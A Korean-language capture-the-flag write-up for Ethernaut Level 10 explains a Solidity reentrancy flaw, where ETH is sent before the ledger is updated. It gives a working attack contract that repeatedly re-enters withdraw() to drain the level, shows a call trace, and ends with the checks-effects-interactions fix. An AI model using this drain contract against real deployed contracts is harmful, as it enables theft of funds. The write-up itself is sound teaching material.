# Ethernaut Level 10: Re-entrancy

> 한 줄 요약: **돈을 먼저 보내고 장부를 나중에 깎으면, 그 사이에 다시 들어와 또 꺼낸다.**

## 목표
컨트랙트 잔액을 0으로

## 코드 (핵심)
```solidity
if (balances[msg.sender] >= _amount) {
    (bool result, ) = msg.sender.call{value: _amount}("");  // 먼저 송금
    if (result) { _amount; }
    balances[msg.sender] -= _amount;                         // 나중에 장부
}
```
취약한 두 줄의 순서는 힌트 없이 찾았다.

## 생각 순서
1. 장부 주인, 출금하는 쪽, 돈 받는 쪽이 **전부 공격 컨트랙트**여야 한다 → `donate(address(this))`.
   - 내 지갑으로 donate하면 `withdraw`를 부르는 컨트랙트의 장부는 0 → 에러도 없이 아무 일도 안 일어남.
2. `receive`에서 반복할 것은 `attack()`이 아니라 **출금만**. 입금은 한 번이면 된다.
3. 멈추는 조건은 내 잔액이 아니라 **레벨 잔액**.
4. 금액은 레벨 잔액에 나누어떨어지게 (0.001 ETH) → 딱 0.

## 풀이
```solidity
contract ReentranceAttack {
    IReentrance target;
    uint256 amount;
    constructor(address _target) { target = IReentrance(_target); }

    function attack() external payable {
        amount = msg.value;
        target.donate{value: msg.value}(address(this));
        target.withdraw(amount);
    }
    receive() external payable {
        if (address(target).balance >= amount) target.withdraw(amount);
    }
}
```
trace(`-vvvv`)로 본 재진입의 모습: 두 번째 `withdraw`가 첫 번째의 **안쪽**에 있다.
```
withdraw
└─ receive
   └─ withdraw   (첫 번째가 아직 안 끝남)
      └─ receive → 레벨이 비어서 멈춤
```

## 0.6 레벨 + 0.8 테스트
- 버전이 달라 `import`, `new` 불가 → 공격 코드는 **인터페이스**, 테스트는 `deployCode("Reentrance.sol:Reentrance")`.
- `pragma`를 0.8로 바꾸면 안 된다. 뺄셈이 0 밑으로 갈 때 revert돼 결과가 달라진다.

## 수정
```solidity
balances[msg.sender] -= _amount;                          // 장부 먼저
(bool result, ) = msg.sender.call{value: _amount}("");
require(result, "transfer failed");                       // 실패하면 장부도 되돌림
```
순서만 바꾸고 `require`를 빼면, 송금 실패 때 사용자 장부만 깎이는 버그가 남는다.
